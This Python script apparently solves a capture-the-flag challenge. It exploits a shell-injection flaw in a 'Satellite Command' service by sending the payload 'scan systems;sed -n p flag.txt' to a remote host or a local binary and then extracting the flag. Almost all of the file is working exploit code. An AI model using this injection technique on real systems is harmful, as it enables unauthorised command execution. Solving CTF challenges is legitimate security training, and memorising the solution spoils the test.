#!/usr/bin/env python3
import argparse
import re
import socket
import ssl
import subprocess
import sys
import time
from pathlib import Path


CHALLENGE_DIR = Path(__file__).resolve().parent / "chal"
DEFAULT_BINARY = CHALLENGE_DIR / "challenge"
PAYLOAD = b"scan systems;sed -n p flag.txt\n"
FLAG_RE = re.compile(rb"(?:MetaCTF|MPTC|flag|picoCTF)\{[^}\r\n]+\}")


def recv_until(sock, marker=b"SATCOM> ", timeout=5.0):
    sock.settimeout(0.2)
    end = time.time() + timeout
    data = bytearray()
    while time.time() < end:
        try:
            chunk = sock.recv(4096)
        except TimeoutError:
            continue
        except socket.timeout:
            continue
        if not chunk:
            break
        data.extend(chunk)
        if marker in data:
            break
    return bytes(data)


def run_remote(host, port, use_ssl=False):
    raw_sock = socket.create_connection((host, port), timeout=8.0)
    if use_ssl:
        context = ssl.create_default_context()
        sock = context.wrap_socket(raw_sock, server_hostname=host)
    else:
        sock = raw_sock

    with sock:
        output = recv_until(sock)
        sock.sendall(PAYLOAD)
        output += recv_until(sock)
        sock.sendall(b"exit\n")
        output += recv_until(sock, timeout=1.0)
    return output


def run_local(binary):
    proc = subprocess.Popen(
        [str(binary)],
        cwd=str(binary.resolve().parent),
        stdin=subprocess.PIPE,
        stdout=subprocess.PIPE,
        stderr=subprocess.STDOUT,
    )
    output, _ = proc.communicate(PAYLOAD + b"exit\n", timeout=5.0)
    return output


def main():
    parser = argparse.ArgumentParser(description="Exploit Satellite Command shell injection.")
    parser.add_argument("--host", help="Remote host")
    parser.add_argument("--port", type=int, help="Remote port")
    parser.add_argument("--ssl", action="store_true", help="Use TLS with SNI for remote service")
    parser.add_argument("--binary", type=Path, default=DEFAULT_BINARY, help="Local challenge binary")
    args = parser.parse_args()

    if bool(args.host) != bool(args.port):
        parser.error("--host and --port must be supplied together")

    output = run_remote(args.host, args.port, args.ssl) if args.host else run_local(args.binary)
    sys.stdout.buffer.write(output)

    match = FLAG_RE.search(output)
    if not match:
        print("[-] No flag pattern found", file=sys.stderr)
        return 1

    print(f"[+] FLAG: {match.group(0).decode()}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
